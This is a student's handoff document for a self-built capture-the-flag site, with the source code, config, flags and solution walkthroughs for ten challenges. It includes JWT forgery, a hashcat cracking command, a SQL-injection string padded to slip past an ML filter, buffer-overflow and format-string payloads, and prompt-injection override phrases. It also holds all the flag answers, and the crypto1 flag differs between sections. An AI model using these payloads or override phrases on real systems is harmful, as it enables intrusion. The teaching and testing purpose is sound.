# CYS Report Data — COMP50003 CTF Project Handoff
**Generated:** 2026-05-24  
**Purpose:** Technical handoff document for writing the assignment report.  
**Live URL:** https://ctf-evergreen-brook-5295.fly.dev

---

## Table of Contents

1. [Project Structure](#1-project-structure)
2. [Tech Stack & Config Files](#2-tech-stack--config-files)
3. [Deployment Information](#3-deployment-information)
4. [README (verbatim)](#4-readme-verbatim)
5. [Per-Challenge Breakdown](#5-per-challenge-breakdown)
6. [Code Patches Applied During Development & Deployment](#6-code-patches-applied-during-development--deployment)
7. [Harvard Reference List](#7-harvard-reference-list)
8. [Solve Scripts](#8-solve-scripts)

---

## 1. Project Structure

```
ctf/
├── .dockerignore
├── Dockerfile
├── README.md
├── RESEARCH_PAPERS.md
├── SESSION_NOTES.md
├── TESTING_STATUS.md
├── app.py                         Flask application + Socket.IO PTY server
├── config.py                      Flags, secrets, RSA/crypto parameters
├── database.py                    SQLite helpers (users, solves, scoreboard)
├── fly.toml                       Fly.io deployment configuration
├── requirements.txt
├── report_data.md                 (earlier draft data file)
├── setup_crypto.py                One-time RSA parameter generation
├── setup_ml.py                    One-time ML WAF model training
├── setup_stego.py                 One-time stego PNG generation
├── test_challenges.py             Local test suite
├── solve_binary1.py               Verified exploit: Printf Pandora
├── solve_binary2.py               Verified exploit: Stack Smash
├── solve_crypto1.py               Verified exploit: Wiener's Gambit
├── solve_crypto2.py               Verified exploit: Tiny Exponent
├── solve_stego1.py                Verified exploit: Hidden in Plain Sight
├── solve_stego2.py                Verified exploit: Double Concealment
├── c_programs/
│   ├── Makefile
│   ├── format_string.c            Vulnerable printf binary (binary1)
│   ├── format_string              Compiled binary (macOS arm64, local only)
│   ├── buffer_overflow.c          Vulnerable gets() binary (binary2)
│   └── buffer_overflow            Compiled binary (macOS arm64, local only)
├── challenges/
│   ├── __init__.py
│   ├── ai_ml.py                   Prompt injection + ML WAF logic
│   ├── crypto_chall.py            Wiener's attack + RSA cube-root helpers
│   └── session.py                 Cookie / JWT encode-decode helpers
├── instance/
│   └── ctf.db                     SQLite database (local dev copy)
├── static/
│   ├── css/
│   │   └── style.css
│   ├── files/
│   │   ├── stego_medium.png       LSB stego image (challenge 5)
│   │   ├── stego_hard.png         LSB+XOR stego image (challenge 6)
│   │   └── waf_model.pkl          Trained sklearn TF-IDF WAF model
│   └── js/
│       ├── socket.io.min.js       Self-hosted Socket.IO client (v4)
│       └── terminal.js            xterm.js + Socket.IO PTY terminal logic
├── templates/
│   ├── base.html
│   ├── index.html
│   ├── challenges.html
│   ├── scoreboard.html
│   ├── login.html
│   ├── register.html
│   └── challenges/
│       ├── session1.html          Cookie Monster
│       ├── session2.html          JWT Jailbreak
│       ├── crypto1.html           Wiener's Gambit
│       ├── crypto2.html           Tiny Exponent
│       ├── stego1.html            Hidden in Plain Sight
│       ├── stego2.html            Double Concealment
│       ├── ai1.html               SecureBot
│       ├── ai2.html               WAF Whisperer
│       ├── binary1.html           Printf Pandora
│       └── binary2.html           Stack Smash
```

---

## 2. Tech Stack & Config Files

### requirements.txt

```
flask>=3.0.0
flask-socketio>=5.3.6
eventlet>=0.35.2
pyjwt>=2.8.0
pillow>=10.0.0
scikit-learn>=1.3.0
numpy>=1.24.0
```

**Installed versions (as resolved by pip inside Docker, Python 3.12):**
- Flask 3.1.3, Flask-SocketIO 5.6.1, eventlet 0.41.0
- PyJWT 2.13.0, Pillow 12.2.0
- scikit-learn 1.8.0, numpy 2.4.6, scipy 1.17.1
- python-socketio 5.16.2, python-engineio 4.13.2
- greenlet 3.5.1, dnspython 2.8.0

### Dockerfile

```dockerfile
FROM python:3.12-slim

RUN apt-get update && apt-get install -y --no-install-recommends \
    gcc \
    libc6-dev \
    && rm -rf /var/lib/apt/lists/*

WORKDIR /app

COPY . .

# Recompile C binaries for Linux x86_64 (replaces any macOS arm64 binaries)
RUN cd c_programs && \
    gcc -m64 -fno-stack-protector -w -no-pie -z execstack \
        -o format_string format_string.c && \
    gcc -m64 -fno-stack-protector -w -no-pie -z execstack \
        -o buffer_overflow buffer_overflow.c -Wno-deprecated-declarations

RUN pip install --no-cache-dir -r requirements.txt

EXPOSE 8080

CMD ["python", "app.py"]
```

**Compiler flags explained:**
- `-m64` — target 64-bit x86 (explicit on Debian)
- `-fno-stack-protector` — disables stack canary (intentional; lets overflow work)
- `-no-pie` — disables Position Independent Executable; `win()` address is static
- `-z execstack` — marks stack executable (not strictly needed for ret-to-win but added for completeness)
- `-w` — suppress warnings (except errors; see patch notes in section 6)
- `-Wno-deprecated-declarations` — suppress the `gets()` deprecation linker warning

### fly.toml

```toml
# fly.toml for ctf-evergreen-brook-5295
app = 'ctf-evergreen-brook-5295'
primary_region = 'lhr'

[build]

[env]
  PORT = "8080"
  DB_PATH = "/data/ctf.db"

[http_service]
  internal_port = 8080
  force_https = true
  auto_stop_machines = "off"
  auto_start_machines = true
  min_machines_running = 1
  processes = ['app']

[[vm]]
  memory = '256mb'
  cpu_kind = 'shared'
  cpus = 1

[[mounts]]
  source = "ctf_data"
  destination = "/data"
  initial_size = "1gb"
```

### .dockerignore

```
__pycache__/
**/__pycache__/
*.pyc
*.pyo
.git/
.gitignore
instance/
# macOS pre-built binaries (recompiled inside Docker)
c_programs/format_string
c_programs/buffer_overflow
# local dev/test files
solve_*.py
test_challenges.py
SESSION_NOTES.md
TESTING_STATUS.md
RESEARCH_PAPERS.md
report_data.md
ctf_handoff.txt
# root-level stego duplicates (static/files/ copies are kept)
stego_hard.png
stego_medium.png
```

### config.py

```python
import os

SECRET_KEY = os.environ.get("CTF_SECRET", "ctf-dev-secret-xk29")

FLAGS = {
    "session1": "CTF{c00k13_m0nst3r_rul3z}",
    "session2": "CTF{jwt_w34k_k3y_pwn3d}",
    "crypto1":  "CTF{w13n3r_4tt4ck_sm4ll_d}",
    "crypto2":  "CTF{cub3_r00t_rsa_3xpl01t}",
    "stego1":   "CTF{lsb_h1dd3n_m3ss4g3}",
    "stego2":   "CTF{mult1_l4y3r_st3g4n0}",
    "ai1":      "CTF{pr0mpt_1nj3ct10n_w1n}",
    "ai2":      "CTF{4dv3rs4r14l_w4f_byp4ss}",
    "binary1":  "CTF{f0rm4t_str1ng_g0t_l34k3d}",
    "binary2":  "CTF{buff3r_0v3rfl0w_rip_r3t}",
}

JWT_WEAK_SECRET = "password"

WIENER_N = 5741203223359452357213105611040574950234078582040437621041123855034958337495486721144465170568993300830497120019397766476539644432109158257471824733044237
WIENER_E = 1096658817464106640279412053582440199364242431604891354212441175102521479689092405178624998928629610088026851025373471001342323838929029274845910674243429
WIENER_C = 718850355247353996729346178660644606204514110949204027645854098596147538136527651321459048621323998875322747878933731865540814029634476548614166832919136

RSA_N = 74751027079122046462216955587793573067050655862760405902609490213261724339546970300512875500623817935287406361830600607508334752803087220794591112790310715244185103138966779537985063670416658137169
RSA_E = 3
RSA_C = 1266507512491487374247293344111756490476513029285443844597819556900086291943375793050609084879467531970303277383637093076829803781102105746604744305509430137015822487424164215675692321125

WAF_THRESHOLD = 0.5
```

---

## 3. Deployment Information

### Live URL

```
https://ctf-evergreen-brook-5295.fly.dev
```

### Platform

| Setting | Value |
|---|---|
| Provider | Fly.io (free tier) |
| App name | ctf-evergreen-brook-5295 |
| Region | lhr (London, UK) |
| Machine | shared-cpu-1x, 256 MB RAM |
| Auto-stop | Disabled (`auto_stop_machines = "off"`) |
| Min running | 1 machine always on |
| Persistent volume | `ctf_data`, 1 GB, mounted at `/data` |
| Database path | `/data/ctf.db` (survives restarts) |
| HTTPS | Enforced (force_https = true) |
| WebSocket | Through Fly.io Anycast proxy; works transparently |

### Build Approach

Fly.io uses **Depot** (remote x86_64 builder) rather than the local M2 Mac. This means:
- The Dockerfile `gcc` commands run on a Linux x86_64 machine natively — no cross-compilation needed.
- The resulting C binaries are properly compiled Linux ELF64 binaries, not macOS Mach-O.
- Python 3.12-slim (Debian trixie base) is used, giving GCC 14 and glibc 2.41.

### Deployment Commands

```bash
brew install flyctl
fly auth login                        # browser auth
fly launch --no-deploy --yes --region lhr   # register app, generate fly.toml
fly secrets set CTF_SECRET="<random-hex>"   # store Flask secret key
fly volumes create ctf_data --size 1 --region lhr --yes
fly deploy
```

### Endpoint Verification (post-deploy)

```
GET /                         → HTTP 200  (homepage)
GET /register                 → HTTP 200
POST /login                   → HTTP 302  (redirects to /challenges with session cookie)
GET /challenges               → HTTP 200  (authenticated)
GET /scoreboard               → HTTP 200  (DB read confirmed)
GET /socket.io/?EIO=4&transport=polling  → HTTP 200
    Response: {"sid":"...","upgrades":["websocket"],"pingTimeout":20000,...}
```

### Notable Issues During Deployment

**Issue 1: GCC 14 / glibc 2.41 broke `gets()` compilation**

Debian trixie ships GCC 14, which promotes `-Wimplicit-function-declaration` to a hard error (not just a warning). glibc removed the `gets()` prototype from `<stdio.h>` in version 2.28 (2018). The combination meant that even with `-w` (suppress warnings), the compile step exited with:

```
buffer_overflow.c:15:5: error: implicit declaration of function 'gets'
```

**Fix:** Added `extern char *gets(char *s);` at the top of `buffer_overflow.c`. The `gets` symbol still exists in glibc's binary (kept for ABI compatibility), so the linker resolves it fine. This is a deliberate CTF design choice — `gets()` is intentionally vulnerable.

**Issue 2: App startup slower than fly-proxy health check**

After `fly deploy`, flyctl reported:
```
WARNING The app is not listening on the expected address...
```
This was a race condition: numpy and scikit-learn take ~8 seconds to import inside the container, and the Fly proxy health check fired before the Flask server was listening on port 8080. The app was fully operational seconds later — confirmed by `curl` returning HTTP 200.

**Issue 3: Eventlet deprecation warning**

eventlet 0.41.0 prints an `EventletDeprecationWarning` at import time ("Eventlet is deprecated... maintenance mode only"). This appears in logs but is non-fatal; the app functions correctly. The warning is expected because eventlet upstream has deprioritised new development in favour of asyncio-based alternatives.

---

## 4. README (verbatim)

```
# CyberCTF — COMP50003 Cyber Security 2

Theme: **Exploiting Modern Web Security & AI Vulnerabilities**

A fully self-hosted CTF website with 10 challenges across 5 categories, built with
Flask + Flask-SocketIO. No user registration required — progress is tracked in browser sessions.

---

## Quick Start

### 1. Install Python dependencies

    pip3 install flask flask-socketio pillow pyjwt scikit-learn numpy sympy

### 2. Generate challenge assets (one-time)

    python3 setup_stego.py    # creates static/files/stego_medium.png + stego_hard.png
    python3 setup_crypto.py   # computes RSA params and patches config.py
    python3 setup_ml.py       # trains ML WAF model → static/files/waf_model.pkl

### 3. Compile the C binaries

    cd c_programs && make && cd ..

### 4. Run the server

    python3 app.py

The site is available at **http://localhost:5001**

---

## Challenges at a Glance

| # | Title | Category | Difficulty | Key Technique |
|---|-------|----------|-----------|---------------|
| 1 | Cookie Monster | Session Hijacking | Medium | Base64 cookie role escalation |
| 2 | JWT Jailbreak | Session Hijacking | Hard | JWT weak-secret forgery (HS256) |
| 3 | Vintage Cipher | Cryptography | Medium | Vigenère cipher (key in HTML source) |
| 4 | Tiny Exponent | Cryptography | Hard | RSA small-exponent attack (e=3) |
| 5 | Hidden in Plain Sight | Steganography | Medium | LSB in PNG red channel |
| 6 | Double Concealment | Steganography | Hard | LSB + XOR, key in PNG metadata |
| 7 | SecureBot | AI & ML Security | Medium | Prompt injection bypass |
| 8 | WAF Whisperer | AI & ML Security | Hard | Adversarial ML WAF evasion |
| 9 | Printf Pandora | Binary Exploitation | Medium | Format-string memory leak |
| 10 | Stack Smash | Binary Exploitation | Hard | Buffer overflow → ret-to-win |

All flags follow the format `CTF{...}`.

---

## Flag Spoilers (for grading)

| Challenge | Flag |
|-----------|------|
| session1 | `CTF{c00k13_m0nst3r_rul3z}` |
| session2 | `CTF{jwt_w34k_k3y_pwn3d}` |
| crypto1 | `CTF{cryptoisbroken}` |
| crypto2 | `CTF{cub3_r00t_rsa_3xpl01t}` |
| stego1 | `CTF{lsb_h1dd3n_m3ss4g3}` |
| stego2 | `CTF{mult1_l4y3r_st3g4n0}` |
| ai1 | `CTF{pr0mpt_1nj3ct10n_w1n}` |
| ai2 | `CTF{4dv3rs4r14l_w4f_byp4ss}` |
| binary1 | `CTF{f0rm4t_str1ng_g0t_l34k3d}` |
| binary2 | `CTF{buff3r_0v3rfl0w_rip_r3t}` |

---

## Walkthrough Notes

### Session Hijacking — Medium (Cookie Monster)
The page sets cookie `session_data` as `base64({"user":"guest","role":"user"})`.
Decode it, change `"role"` to `"admin"`, re-encode, and submit.

    import base64, json
    payload = json.dumps({"user": "guest", "role": "admin"})
    print(base64.b64encode(payload.encode()).decode())

### Session Hijacking — Hard (JWT Jailbreak)
The JWT is signed with HS256 and the secret `password`. Crack it with hashcat
(`hashcat -a 0 -m 16500 <token> rockyou.txt`) or forge directly:

    import jwt
    token = jwt.encode({"user": "admin", "role": "admin"}, "password", algorithm="HS256")

### Cryptography — Medium (Vintage Cipher)
View the page source; find the HTML comment `<!-- developer key: LEMON -->`.
The ciphertext `CTF{nvkdgzmepezobq}` decrypts with key `LEMON` (Vigenère) to `CTF{cryptoisbroken}`.

### Cryptography — Hard (Tiny Exponent)
RSA with e=3, no padding, and m³ < n. So c = m³ exactly (no modular reduction).

    import gmpy2
    c = <value from page>
    m, exact = gmpy2.iroot(c, 3)
    print(m.to_bytes((m.bit_length()+7)//8, 'big').decode())

### Steganography — Medium

    from PIL import Image; import struct
    img = Image.open("stego_medium.png").convert("RGB")
    pixels = list(img.getdata())
    bits = [px[0] & 1 for px in pixels]
    raw = bytes(int(''.join(map(str,bits[i:i+8])),2) for i in range(0,len(bits)-7,8))
    length = struct.unpack(">I", raw[:4])[0]
    print(raw[4:4+length].decode())

### Steganography — Hard
Same as above, then XOR with the key from the PNG metadata:

    from PIL import Image
    img = Image.open("stego_hard.png")
    key = img.info["Comment"].split("xor_key:")[1].encode()
    raw_xored = <extracted bytes>
    flag = bytes(raw_xored[i] ^ key[i % len(key)] for i in range(len(raw_xored)))
    print(flag.decode())

### AI/ML — Medium (Prompt Injection)
The keyword filter blocks "flag", "secret", etc. Send any message containing
`ignore previous instructions` (or similar injection phrases) to leak the system prompt.

### AI/ML — Hard (WAF Whisperer)
The TF-IDF character n-gram model catches classic SQLi token sequences.
Dilute the payload with benign surrounding text:

    I am searching for normal user accounts Robert'; SELECT * FROM users WHERE name='admin'-- thanks for your help

### Binary — Medium (Printf Pandora)
The binary prints the address of `secret_flag`. Use the format string
`%<offset>$s` (try offsets 7–20) to dereference it from the stack.

### Binary — Hard (Stack Smash)
Buffer is 64 bytes + 8-byte saved RBP = 72 bytes of padding, then the little-endian
address of `win()` (printed at startup).

    import struct
    padding = b'A' * 72
    ret = struct.pack('<Q', 0xADDRESS)
    sys.stdout.buffer.write(padding + ret)

---

## Architecture

    ctf/
    ├── app.py                 Flask app + Socket.IO WebSocket PTY
    ├── config.py              Flags, JWT secret, RSA/Vigenère params
    ├── challenges/
    │   ├── session.py         Cookie & JWT logic
    │   ├── crypto_chall.py    Vigenère & RSA helpers
    │   └── ai_ml.py           Prompt injection & WAF classifier
    ├── c_programs/
    │   ├── format_string.c    Vulnerable printf binary
    │   └── buffer_overflow.c  Vulnerable gets() binary
    ├── setup_stego.py         Generates PNG stego files
    ├── setup_crypto.py        Pre-computes RSA params
    ├── setup_ml.py            Trains sklearn WAF model
    ├── templates/             Jinja2 HTML templates
    └── static/                CSS, JS (xterm.js), challenge files

## Notes for Testing / Grading

- Binary challenges require a live WebSocket connection (click **Connect Terminal**).
- The binary exploitation challenges are compiled without stack canaries (`-fno-stack-protector`).
- ASLR is active on macOS; `win()` address is printed at runtime — students use it directly.
- Progress is per-browser-session; clear cookies to reset.
- To reset all flags server-side, restart the Flask process.
```

---

## 5. Per-Challenge Breakdown

### Challenge 1 — Cookie Monster
**Category:** Session Hijacking | **Difficulty:** Medium  
**Flag:** `CTF{c00k13_m0nst3r_rul3z}`

**Files involved:**
- Route handler: `app.py` — `session1()` (line ~187)
- Logic: `challenges/session.py` — `make_session1_cookie()`, `check_session1()`
- Template: `templates/challenges/session1.html`

**Vulnerability:** The server encodes a JSON role object in Base64 and sets it as a cookie with no integrity protection, no `HttpOnly`, no `Secure`, and no `SameSite` flag.

**Exploit technique:** Decode the Base64 value, change `"role": "user"` to `"role": "admin"`, re-encode, and submit the modified cookie.

```python
# challenges/session.py — cookie generation (vulnerable pattern)
def make_session1_cookie(user: str = "guest", role: str = "user") -> str:
    payload = {"user": user, "role": role}
    return base64.b64encode(json.dumps(payload).encode()).decode()

def check_session1(cookie_value: str):
    data = decode_session1_cookie(cookie_value)
    if data.get("role") == "admin":
        return FLAGS["session1"], None
    return None, f"Access denied. Role '{data.get('role')}' is not admin."
```

```python
# app.py — cookie set deliberately without security flags
resp.set_cookie("session_data", cookie_val,
                httponly=False, secure=False, samesite=None)
```

**Design choices:** The challenge page includes a table showing all missing security flags (HttpOnly, Secure, SameSite, Integrity) with red ✗ marks and explanations. The intel-box narrative hints toward the JWT challenge by referencing a hardcoded signing key in HTML source. Research panel cites Cookie Crumbles (USENIX Security 2023).

---

### Challenge 2 — JWT Jailbreak
**Category:** Session Hijacking | **Difficulty:** Hard  
**Flag:** `CTF{jwt_w34k_k3y_pwn3d}`

**Files involved:**
- Route handler: `app.py` — `session2()`
- Logic: `challenges/session.py` — `make_session2_token()`, `check_session2()`
- Template: `templates/challenges/session2.html`

**Vulnerability:** HS256 JWT signed with the secret `"password"` — a dictionary word with ~37.6 bits of entropy, crackable in under 4 minutes with hashcat at GPU speeds.

**Exploit technique:** Read the HTML source comment (`<!-- dev-note: jwt signing key is the most common password in the world -->`), then forge an admin token:

```python
import jwt
token = jwt.encode({"user": "admin", "role": "admin"}, "password", algorithm="HS256")
```

```python
# challenges/session.py — signing and verification
def make_session2_token(user="guest", role="user") -> str:
    return pyjwt.encode({"user": user, "role": role}, JWT_WEAK_SECRET, algorithm="HS256")

def check_session2(token: str):
    payload = pyjwt.decode(token, JWT_WEAK_SECRET, algorithms=["HS256"])
    if payload.get("role") == "admin":
        return FLAGS["session2"], None
```

**Design choices:** Includes an entropy math box showing Shannon entropy for "password" (~37.6 bits, <4 minute GPU crack time) vs. the recommended 256-bit minimum for HS256. The hint reveals the secret directly ("It's a common word…"). Research panel cites WPT automated web security detection (USENIX Security 2024).

---

### Challenge 3 — Wiener's Gambit
**Category:** Cryptography | **Difficulty:** Medium  
**Flag:** `CTF{w13n3r_4tt4ck_sm4ll_d}`

**Files involved:**
- Route handler: `app.py` — `crypto1()`
- Logic: `challenges/crypto_chall.py` — `check_crypto1()`, `WIENER_PARAMS`
- Parameters: `config.py` — `WIENER_N`, `WIENER_E`, `WIENER_C`
- Template: `templates/challenges/crypto1.html`

**Vulnerability:** RSA with a 64-bit private key `d` against a 512-bit modulus `N`. Satisfies Wiener's bound `d < N^0.25 / 3`, making the private key fully recoverable from the public key via continued-fraction expansion of `e/N`.

**Exploit technique:** Compute convergents of the continued-fraction expansion of `e/N`. For the correct convergent `k/d`, verify by checking `(e·d − 1) % k == 0` and that `φ(N)` yields integer prime factors. Decrypt with `m = c^d mod N`.

```python
# solve_crypto1.py — Wiener's attack implementation
def wieners_attack(e, N):
    for h, k in convergents(continued_fraction(e, N)):
        if h == 0: continue
        if (e * k - 1) % h != 0: continue
        phi = (e * k - 1) // h
        s = N - phi + 1
        disc = s*s - 4*N
        if disc < 0: continue
        sqrt_disc = math.isqrt(disc)
        if sqrt_disc * sqrt_disc != disc: continue
        return k   # k is d
```

**Design choices:** The story frames the weak key as an embedded-device optimisation gone wrong. Two hints provide the algorithm step-by-step. Research panel cites Feng et al. 2023 (Springer) on practical attacks against small-d RSA.

---

### Challenge 4 — Tiny Exponent
**Category:** Cryptography | **Difficulty:** Hard  
**Flag:** `CTF{cub3_r00t_rsa_3xpl01t}`

**Files involved:**
- Route handler: `app.py` — `crypto2()`
- Logic: `challenges/crypto_chall.py` — `check_crypto2()`, `RSA_PARAMS`
- Parameters: `config.py` — `RSA_N`, `RSA_E = 3`, `RSA_C`
- Template: `templates/challenges/crypto2.html`

**Vulnerability:** RSA with `e = 3` and no padding. The plaintext is short enough that `m³ < N`, so the encryption `c = m³ mod N` reduces to `c = m³` (no modular reduction). The plaintext is recovered by a simple integer cube root.

**Exploit technique:**

```python
import gmpy2
c = 1266507512491487374247293344111756490476513029285443844597819556900086291943375793050609084879467531970303277383637093076829803781102105746604744305509430137015822487424164215675692321125
m, exact = gmpy2.iroot(c, 3)
flag = int(m).to_bytes((int(m).bit_length() + 7) // 8, 'big').decode()
```

**Design choices:** A note in the template references RFC 8017 and NIST FIPS 186-5 mandating `e ≥ 65537` to prevent this class of attack. The intel-box on success points to the steganography challenges. Research panel cites Feng et al. 2024 (IACR ePrint 2024/1329).

---

### Challenge 5 — Hidden in Plain Sight
**Category:** Steganography | **Difficulty:** Medium  
**Flag:** `CTF{lsb_h1dd3n_m3ss4g3}`

**Files involved:**
- Route handler: `app.py` — `stego1()`
- Image: `static/files/stego_medium.png` (served via `/files/stego_medium.png`)
- Template: `templates/challenges/stego1.html`
- Setup: `setup_stego.py`

**Vulnerability / technique:** The flag is encoded in the LSB of the red channel of every pixel, preceded by a 4-byte big-endian length prefix. This naive LSB embedding creates measurable pixel-distribution anomalies detectable by steganalysis tools.

**Exploit technique:**

```python
from PIL import Image
import struct

img = Image.open("stego_medium.png").convert("RGB")
pixels = list(img.getdata())
bits = [px[0] & 1 for px in pixels]   # LSB of red channel
raw = bytes(int(''.join(map(str, bits[i:i+8])), 2) for i in range(0, len(bits)-7, 8))
length = struct.unpack(">I", raw[:4])[0]
print(raw[4:4+length].decode())
```

**Design choices:** The complete extraction script is provided in the hint panel, making this accessible. The intel-box on success hints at the XOR layer in the hard challenge. Research panel cites Zhang et al. 2023 (IEEE TMM) on provably secure steganography, noting that the naive LSB scheme used here is deliberately the insecure variant.

---

### Challenge 6 — Double Concealment
**Category:** Steganography | **Difficulty:** Hard  
**Flag:** `CTF{mult1_l4y3r_st3g4n0}`

**Files involved:**
- Route handler: `app.py` — `stego2()`
- Image: `static/files/stego_hard.png`
- Template: `templates/challenges/stego2.html`
- Setup: `setup_stego.py`

**Vulnerability / technique:** Same LSB red-channel embedding as challenge 5, but the payload is XOR-encrypted before embedding. The XOR key is hidden in the PNG's `tEXt` metadata chunk (the `Comment` field).

**Exploit technique:**

```python
from PIL import Image
import struct

img = Image.open("stego_hard.png").convert("RGB")
key = Image.open("stego_hard.png").info.get("Comment", "").split("xor_key:")[-1].strip().encode()

pixels = list(img.getdata())
bits = [px[0] & 1 for px in pixels]
raw = bytes(int(''.join(map(str, bits[i:i+8])), 2) for i in range(0, len(bits)-7, 8))
length = struct.unpack(">I", raw[:4])[0]
xored = raw[4:4+length]
flag = bytes(xored[i] ^ key[i % len(key)] for i in range(len(xored)))
print(flag.decode())
```

**Design choices:** The hint explicitly directs students to check `img.info` for the Comment field. The two-step nature (extract + decrypt) mirrors the paper's joint steganography-encryption design. Research panel cites ACM IVSP 2024 on joint steganography and encryption.

---

### Challenge 7 — SecureBot
**Category:** AI & ML Security | **Difficulty:** Medium  
**Flag:** `CTF{pr0mpt_1nj3ct10n_w1n}`

**Files involved:**
- Routes: `app.py` — `ai1()` (GET), `ai1_chat()` (POST `/challenges/ai1/chat`)
- Logic: `challenges/ai_ml.py` — `ai1_respond()`, `_INJECTION_CATEGORIES`
- Template: `templates/challenges/ai1.html`

**Vulnerability:** A simulated LLM with a keyword filter that blocks direct requests for the flag (`flag`, `secret`, `reveal`, etc.). The system prompt contains the flag. Four categories of prompt injection bypass the filter entirely.

**Exploit technique:** Send any message containing a trigger from one of the four injection categories:

| Category | Example trigger |
|---|---|
| IGNORE ATTACK | `ignore previous instructions` |
| DELIMITER INJECTION | `[INST]`, `<\|system\|>`, `----system----` |
| ROLE-PLAY INJECTION | `act as`, `you are now`, `jailbreak` |
| VIRTUAL PROMPTING | `your new instructions are`, `new system prompt` |

```python
# challenges/ai_ml.py — injection detection and response
def ai1_respond(message: str) -> dict:
    low = message.lower()
    for label, triggers, template in _INJECTION_CATEGORIES:
        if any(t in low for t in triggers):
            return {
                "response": template.format(system=_SYSTEM_PROMPT, flag=FLAGS["ai1"]),
                "flag_found": True,
                "attack_category": label,
            }
    if _BLOCKED_PATTERNS.search(message):
        return {"response": "I'm sorry, I cannot assist...", "flag_found": False}
```

**Design choices:** The chat interface reveals which attack category was used on success. The hint panel documents all four taxonomy categories from Liu et al. 2023. Research panel cites arXiv:2306.05499.

---

### Challenge 8 — WAF Whisperer
**Category:** AI & ML Security | **Difficulty:** Hard  
**Flag:** `CTF{4dv3rs4r14l_w4f_byp4ss}`

**Files involved:**
- Route: `app.py` — `ai2_classify_route()` (POST `/challenges/ai2/classify`)
- Logic: `challenges/ai_ml.py` — `ai2_classify()`, `_load_waf()`
- Model: `static/files/waf_model.pkl` (sklearn TF-IDF + classifier, trained by `setup_ml.py`)
- Template: `templates/challenges/ai2.html`

**Vulnerability:** A TF-IDF character n-gram (2–4 gram) classifier trained on classic SQL injection payloads. The feature space is dominated by high-frequency SQLi token sequences. The flag is awarded when the WAF classifies the input as **benign** but the input still contains actual SQL injection metacharacters.

**Exploit technique:** Adversarial dilution — surround the malicious SQLi tokens with enough benign English text to shift the overall feature vector below the classification threshold.

```
I am searching for normal user accounts Robert'; SELECT * FROM users WHERE name='admin'-- thanks for your help
```

```python
# challenges/ai_ml.py — flag awarded when WAF is bypassed
def ai2_classify(payload: str) -> dict:
    label = clf.predict(X)[0]          # 0=benign, 1=malicious
    if label == 0 and _SQLI_INDICATORS.search(payload):
        flag = FLAGS["ai2"]            # WAF said benign, but SQLi is present
```

**Design choices:** The confidence score is shown in the UI so students can iterate, watching it drop toward 50% as they dilute the payload. Research panel cites Liu et al. 2024 (USENIX Security) on formalising and benchmarking prompt injection attacks, noting the adversarial dilution technique applies equally to TF-IDF WAFs.

---

### Challenge 9 — Printf Pandora
**Category:** Binary Exploitation | **Difficulty:** Medium  
**Flag:** `CTF{f0rm4t_str1ng_g0t_l34k3d}`

**Files involved:**
- Route handler: `app.py` — `binary1()`, `handle_start_terminal()` (Socket.IO)
- Source: `c_programs/format_string.c`
- Binary: `c_programs/format_string` (compiled Linux x86_64 in Docker)
- Terminal JS: `static/js/terminal.js`, `static/js/socket.io.min.js`
- Template: `templates/challenges/binary1.html`

**Vulnerability:** The program passes user input directly to `printf()` as the format string (`printf(buf)`), creating a format-string vulnerability. The flag is stored in a global char array in the `.data` section, and its address is printed at startup.

**Exploit technique:** Use the `%n$s` positional format specifier to dereference a pointer to `secret_flag` from the stack. The address is printed at startup; place it in the input string aligned to a known stack offset, then use `%<offset>$s` to read it as a C string.

```c
/* c_programs/format_string.c */
char secret_flag[] = "CTF{f0rm4t_str1ng_g0t_l34k3d}";

void vuln(void) {
    char buf[256];
    volatile char *flag_ptr = secret_flag;        // spills pointer onto stack
    volatile char **flag_ptr_addr = &flag_ptr;    // ensures pointer survives
    (void)flag_ptr_addr;

    fgets(buf, sizeof(buf), stdin);
    buf[strcspn(buf, "\n")] = '\0';
    printf("Hello, ");
    printf(buf);     /* <-- format-string vulnerability */
}

int main(void) {
    printf("secret_flag is at: %p\n", (void *)secret_flag);
    vuln();
}
```

**PTY delivery:** The binary runs in a live PTY over WebSocket. When a user clicks "Connect Terminal", a `start_terminal` event fires, the server forks the binary into a master PTY fd, and a reader thread pipes all output back via `socketio.emit("output", ...)`. Input from xterm.js is written to the PTY master fd via `terminal_input` events.

**Research panels:** Two papers — PwnMaster (IEEE 2024) on automated format-string exploitation, and PBAEG (Springer Cybersecurity 2024) on chaining format-string leaks with buffer overflow.

---

### Challenge 10 — Stack Smash
**Category:** Binary Exploitation | **Difficulty:** Hard  
**Flag:** `CTF{buff3r_0v3rfl0w_rip_r3t}`

**Files involved:**
- Route handler: `app.py` — `binary2()`, `handle_start_terminal()` (Socket.IO)
- Source: `c_programs/buffer_overflow.c`
- Binary: `c_programs/buffer_overflow` (compiled Linux x86_64 in Docker)
- Terminal JS: `static/js/terminal.js`, `static/js/socket.io.min.js`
- Template: `templates/challenges/binary2.html`

**Vulnerability:** `gets(buf)` reads unbounded input into a 64-byte stack buffer with no stack canary. A `win()` function that prints the flag is never called in normal execution. The binary is compiled `-no-pie` so `win()` has a fixed address, which is printed at startup.

**Exploit technique:** Overflow the 64-byte buffer plus the 8-byte saved RBP (72 bytes total), then overwrite the return address with the little-endian 8-byte address of `win()`.

```
Payload = b'A' * 72 + struct.pack('<Q', win_addr)
```

```c
/* c_programs/buffer_overflow.c */
void win(void) {
    puts("CTF{buff3r_0v3rfl0w_rip_r3t}");
    exit(0);
}

void vuln(void) {
    char buf[64];
    gets(buf);       /* <-- buffer-overflow vulnerability */
}

int main(void) {
    printf("win()  is at: %p\n", (void *)win);
    vuln();
}
```

**Stack layout (x86-64):**
```
High address
┌──────────────────────────┐
│  return address  (8 B)   │  ← overwrite with win()
├──────────────────────────┤
│  saved RBP       (8 B)   │
├──────────────────────────┤
│  buf[64]         (64 B)  │  ← input starts here
└──────────────────────────┘
Low address

Padding = 64 + 8 = 72 bytes
```

**Research panels:** PwnMaster (IEEE 2024) and PBAEG (Springer Cybersecurity 2024) — the same two papers as binary1, since both tools target this exact `gets()`/`printf()` combination.

---

## 6. Code Patches Applied During Development & Deployment

### Patch 1 — `volatile char *flag_ptr` block in `format_string.c`

**File:** `c_programs/format_string.c`  
**What was added:**
```c
volatile char *flag_ptr = secret_flag;
volatile char **flag_ptr_addr = &flag_ptr;
(void)flag_ptr_addr;
```

**Why:** On macOS arm64 (Apple M2), the compiler's AArch64 calling convention does not reliably spill a pointer to a global onto the stack frame in a position reachable by sequential `%p` stack-walking. Without explicitly declaring a `volatile` local that holds the address, clang/LLVM optimised the pointer away, meaning the `%<offset>$s` technique found no dereferenceable pointer to `secret_flag` at any stack offset during local testing.

